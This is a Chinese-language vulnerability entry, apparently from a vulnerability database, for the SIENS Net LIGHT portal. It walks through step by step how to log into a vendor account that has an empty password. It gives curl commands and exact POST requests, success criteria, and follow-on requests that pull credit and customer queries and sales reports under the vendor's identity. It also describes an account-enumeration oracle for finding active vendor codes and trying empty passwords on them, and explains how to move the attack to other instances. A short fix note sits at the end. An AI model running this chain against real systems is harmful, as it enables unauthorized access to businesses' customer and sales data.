# SIENS Net LIGHT：厂商（vendedor）登录分支空口令登录 → acesso_restrito 受限区

## 1. 指纹与适用面
- 产品：SIENS Net LIGHT（PHP 前端 + COBOL 后端）。登录页 `/index.php`，表单 POST 回同一 `/index.php`，带 `action=validate_captcha`。
- 指纹：`GET /index.php` → 200，约 34 KB；正文含 `<script>var sessao = "<32hex>"</script>`，且响应头 `Set-Cookie: <同名 >=<值>` 与之一致（**未登录即下发半匿名会话**）。
- 入口有多个登录分支。本攻击面是 `txt_tipo_acesso=1`（厂商/vendedor 登录）：关键字段 `txt_codvend`（6 位厂商码）与 `txt_senha` / `txt_senha_1`。

## 2. 前置条件
1. 目标 HTTPS 可达（样例 Apache/2.4.58）。
2. 无需账号、口令、验证码；一次 `GET /index.php` 即得成对的 Cookie + `sessao`。
3. 已知或枚举出一个**口令为空**的厂商码（样例为 `000003`，对应内部 user id `1000003`）。

## 3. 复现步骤

### 3.0 取成对的半匿名会话
Cookie 与 `sessao` 必须来自同一次 GET；混用会掉进约 116 B 的会话跳转壳。

```bash
curl -sk --noproxy '*' -c ck.txt -o idx.html "https://<HOST>/index.php"
SID=$(grep -o 'var sessao = "[0-9a-f]*"' idx.html | head -1 | sed 's/.*"\(.*\)"/\1/')
```

期望：200 / ~34048 B；`Set-Cookie: <32hex>=<val>`；正文 `var sessao = "<32hex>"`（同名同值）。

### 3.1 空口令提交厂商登录

```http
POST /index.php HTTP/1.1
Host: <HOST>
Cookie: <3.0 的同一次会话 Cookie>
Content-Type: application/x-www-form-urlencoded
Content-Length: <auto>

action=validate_captcha&sessao=<SID>&aplEmp=<VENDOR_ALIAS>&txt_conceitoNovoSenha=S&txt_aux_codemp=&txt_tipo_login=1&txt_apelido_TB=&txt_senha=&txt_senha_1=&txt_esqueci_cpfcnpj=&txt_esqueci_email=&txt_end_prgs=&txt_tipo_acesso=1&txt_esqueci_senha=N&txt_cpf_cnpj=00000000000&txt_codusr=1999999&txt_codvend=000003&txt_cpf_cnpj_vend=00000000000&txt_codemp=01&txt_codemp_vend=01
```

要点：
- `txt_senha` 与 `txt_senha_1` 要**存在且为空值**，不要省略字段。
- `txt_cpf_cnpj` / `txt_cpf_cnpj_vend` 可填全 0——该分支不校验 CPF（同请求换非法校验位/合法 CPF 结果一致）。

成功判据：

```http
HTTP/1.1 302 Found
Location: acesso_restrito.php?sessao=<SID>
Content-Length: 1
```

### 3.2 带同一会话进入受限区

```bash
curl -sk --noproxy '*' -b ck.txt "https://<HOST>/acesso_restrito.php?sessao=$SID" \
  | iconv -f ISO-8859-1 -t UTF-8 > acesso.html
grep -Ei 'Vendedor:|meusAvisos|acesso_vendedor' acesso.html
```

判据（200 / ~36961 B，正文出现）：

```
Vendedor: 000003 - <VENDOR_NAME> (<VENDOR_ALIAS>)
<EMPRESA_NO> - <VENDOR_COMPANY>
var meusAvisos = new avisos('https://<HOST>/acessos/avisos_1000003');
var acesso_vendedor = "S";
```

即后端已把该会话认定为 vendedor `1000003`——**真实厂商身份，而非半匿名会话**。

### 3.3 用该身份驱动真实业务程序（确认权限落地）

```http
POST /programas/0104.php HTTP/1.1
Host: <HOST>
Cookie: <同一会话 Cookie>
Content-Type: application/x-www-form-urlencoded

sessao=<SID>
```

判据（200 / ~18320 B，页脚 Complemento）：

```
[ProgCobol: (net0000.int)][Acesso: 00183555][Usu: 1000003 - <VENDOR_ALIAS> ][Emp: 01]
```

同会话可驱动：`0104`（厂家额度/客户查询）、`0550`（Grupo/Quota 客户额度查询）、`7601`（销售报表）等，均返回真实业务页面。

### 3.4 反证：根因是「口令为空」，不是登录逻辑放行

把同一请求的 `txt_senha` / `txt_senha_1` 改成非空错误值（如 `123456`）重放：

```
HTTP/1.1 200 / ~18580 B
ERRO: Vendedor (0000003) com a SENHA incorreta.
```

空值被接受、非空错误值被拒 → 该账号口令为空串，判定成立。
（若改成非空后仍然 302，那才是鉴权被整体跳过，性质不同，需另立条目。）

### 3.5 顺带：厂商码存在性/在职状态三态 oracle

同一接口仅改 `txt_codvend`，应答互斥：

| 应答 | 含义 |
|---|---|
| `Vendedor (0000003) com a SENHA incorreta.` | 存在且启用，口令非空 |
| `Vendedor (111111) está incorreto. (1)` | 厂商码不存在 |
| `Vendedor (000001) não está ativo no sistema.` | 存在但已停用 |

码空间为 6 位纯数字，真实账号多在小号段。可低速枚举「存在且启用」的码，再逐个试空口令。
注意应答里显示的码是**补零到 7 位**的形式（`000003` → `0000003`），不是另一个账号。

## 4. 判据汇总
| 观察 | 结论 |
|---|---|
| 302 + `Location: acesso_restrito.php?sessao=<SID>` | 空口令登录被接受 |
| `acesso_restrito` 含 `Vendedor: … / avisos_<id> / acesso_vendedor="S"` | 会话已升级为该厂商身份 |
| `/programas/0104.php` 的 Complemento 出现 `Usu: <id>` | 后端采信该身份 |
| 非空错误口令 → `SENHA incorreta` | 根因是空口令，非鉴权缺失 |

## 5. 失败时的常见原因
1. **302 但后续落到约 116 B 跳转壳**：Cookie 与 `sessao` 不是同一次 GET 取的。
2. **200 + `SENHA incorreta`**：该厂商码口令非空，换下一个候选，不代表目标不适用。
3. **200 + `está incorreto`**：厂商码不存在，注意补零显示。
4. **假 200**：本机若挂 HTTP 代理，必须 `curl --noproxy '*'`（python requests 用 `trust_env=False`），否则会拿到代理页。
5. **厂商名匹配不到**：响应是 ISO-8859-1，先 `iconv -f ISO-8859-1 -t UTF-8` 再 grep。
6. **第二实例/另一 vhost**：同产品族门户（如另一台 SIENS Net 实例）同接口同参数，直接换 `<HOST>` 平移验证即可，实例间数据面相对独立。

## 6. 与库内其他 SIENS Net 条目的区别
- 库内 `/programas/*.php` 系列条目（9611 / 0000 / 0104）走的是**半匿名会话直接透传 `sessao` 参数**，不产生身份。
- 本条是通过**登录接口**把会话提升为具名厂商身份，因此页内出现真实厂商名、内部 user id、`acesso_vendedor="S"`，并能驱动需身份的业务程序。两者根因不同，修复面也不同（本条修法是把该账号口令置非空 / 校验 CPF / 禁止空口令提交）。